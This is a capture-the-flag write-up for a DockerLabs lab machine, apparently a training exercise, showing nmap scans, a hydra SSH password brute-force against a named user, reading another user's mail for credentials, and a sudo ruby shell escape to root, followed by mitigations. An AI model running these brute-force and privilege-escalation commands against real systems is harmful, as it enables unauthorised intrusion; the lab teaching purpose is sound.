
# 🐳 DockerLabs - BreakMySSH


# 📌 General information

| Machine    | Difficulty | Author  | Target IP  | Category               |
| ---------- | ---------- | ------- | ---------- | ---------------------- |
| Vacaciones | Very easy  | Romabri | 172.17.0.2 | Service: ssh (22 port) |

![](vacaciones/vacaciones.png)


# 🎯 Objective

Identify exposed services, detect vulnerabilities, and gain access to the target system.


# 🛠️ Tools

- ***ping***: Connectivity and range check
- ***nmap***: Port and services scanning, recognition and alternative ssh brute force attack
- ***curl***: web requests
- ***hydra***: ssh brute force attacks


# 🔌 Ports

| Port | Service |
| ---- | ------- |
| 22   | ssh     |


# 🩻 Network scan with ***nmap***

First, search for reachable hosts with
```bash
nmap -sn 172.17.0.0/24
```

![](vacaciones/img_1.png)


# 📡 Connectivity with ***ping***

```bash
ping -c4 172.17.0.2
```

Result:
![](vacaciones/img_2.png)


# 🩻 Port scan with ***nmap***

Scan target host ports using `nmap` with

```bash
nmap -p- -Pn -sS -sV -sC -O 172.17.0.2
```

![](vacaciones/img_3.png)


# 🌐 Web requests

After obtain the results with ports 22 and 80 opened, we can send a request to host with `curl` as follows

```
curl -i http://172.17.0.2
```

The result is

![](vacaciones/img_4.png)

There's just a message that give us a hint about the system users. With this information, we can try a brute force attack


# 💣 Brute Force Attack

We can run a brute force attack running the `hydra` command as follows

```bash
hydra -l camilo -P /usr/share/wordlists/rockyou.txt -t 4 -v ssh://172.17.0.2
```

The result is:

![](vacaciones/img_5.png)


# 🔗 The ssh connection

Once we obtain the valid credentials, we can connect through ssh to host target

![](vacaciones/img_6.png)

Now that we're connected with found credentials, we can check the mail mentioned in web page from Juan user in path `/var/mail/camilo`

![](vacaciones/img_7.png)

Now we have the password for user Juan, that may have root permissions

![](vacaciones/img_8.png)


# 📈 Privilege escalation

Checking the root access with `sudo -l` we obtain the following result:

![](vacaciones/img_9.png)

With this information, we can run an interactive shell running

```bash
sudo ruby -e 'exec "/bin/sh"'
```

***Root access obtained!***


# 🔑 Key points

- Vulnerable password in SSH service
- Easy access to possible system users in web page
- The SSH configuration fails to limit authentication attempts


# ☠️ Impact

- Full system compromise.
- Root level access obtained.


# 🔐 Mitigation

- Use stronger password.
- Add account lockout.
- Use ssh key authentication.
- Take care of what appears on web pages.


# 📜 Conclusion

Target machine exploited successfully

1. Indentify open ports.
2. Web requests to server
3. Using `hydra` or `medusa` for a brute-force attacj through ssh.
4. Valid credentials detection.
5. Connecting via ssh with found credentials.